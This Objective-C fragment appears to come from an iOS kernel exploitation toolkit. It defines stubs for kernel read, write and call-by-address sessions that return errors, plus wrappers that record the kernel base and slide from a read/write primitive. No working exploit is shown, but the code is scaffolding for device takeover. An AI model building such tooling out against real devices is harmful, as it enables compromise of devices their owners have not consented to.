KRWDuoSessionLoss krw_duo_general_session_loss(void) {
    return KRWDuoSessionLossNone;
}
pid_t krw_duo_general_session_pid(void) { return -1; }
uint64_t krw_duo_general_session_generation(void) { return 0; }
BOOL krw_duo_general_call_name(const char *name, const uint64_t *args,
                               uint64_t *result, NSError **error) {
    (void)name; (void)args; (void)result;
    if (error) *error = [NSError errorWithDomain:@"CyanideCompat" code:1
        userInfo:@{NSLocalizedDescriptionKey: @"Duo general session is not active (TaskRop path)"}];
    return NO;
}
BOOL krw_duo_general_call_address(uint64_t address, const uint64_t *args,
                                  uint64_t *result, NSError **error) {
    (void)address; (void)args; (void)result;
    if (error) *error = [NSError errorWithDomain:@"CyanideCompat" code:1
        userInfo:@{NSLocalizedDescriptionKey: @"Duo general session is not active (TaskRop path)"}];
    return NO;
}
BOOL krw_duo_general_read(uint64_t address, void *buffer, size_t size,
                          NSError **error) {
    (void)address; (void)buffer; (void)size;
    if (error) *error = [NSError errorWithDomain:@"CyanideCompat" code:1
        userInfo:@{NSLocalizedDescriptionKey: @"Duo general session is not active (TaskRop path)"}];
    return NO;
}
BOOL krw_duo_general_write(uint64_t address, const void *buffer, size_t size,
                           NSError **error) {
    (void)address; (void)buffer; (void)size;
    if (error) *error = [NSError errorWithDomain:@"CyanideCompat" code:1
        userInfo:@{NSLocalizedDescriptionKey: @"Duo general session is not active (TaskRop path)"}];
    return NO;
}
BOOL krw_duo_general_run_loop(unsigned milliseconds, NSError **error) {
    (void)milliseconds;
    if (error) *error = [NSError errorWithDomain:@"CyanideCompat" code:1
        userInfo:@{NSLocalizedDescriptionKey: @"Duo general run loop is not available"}];
    return NO;
}
void krw_duo_general_set_live_pump(BOOL enabled, unsigned sliceMs) {
    (void)enabled; (void)sliceMs;
}
BOOL TerminusDuoCleanupReopenSuffices(void) { return NO; }

// ---------------------------------------------------------------------------
// kernel_session
// ---------------------------------------------------------------------------

int kernel_session_start(void) {
    offsets_init();
    KRWInfo info = krw_info();
    g_kernel_base = info.kernelBase;
    g_kernel_slide = info.kernelSlide;
    return krw_is_ready() ? 0 : -1;
}

int kernel_session_recover(void) { return kernel_session_start(); }
void kernel_session_set_full_run_notice(void (^notice)(void)) { (void)notice; }
bool kernel_session_active(void) { return krw_is_ready(); }
bool kernel_session_peek_live(void) { return krw_is_ready(); }
bool kernel_session_ready(void) { return krw_is_ready(); }
bool kernel_session_shutdown(void) { return true; }
bool kernel_session_preserve(void) { return true; }
bool kernel_session_finish_run(void) { return true; }
bool kernel_session_ready_for_teardown(void) { return krw_is_ready(); }
void kernel_session_preflight_cleanup(void) {}
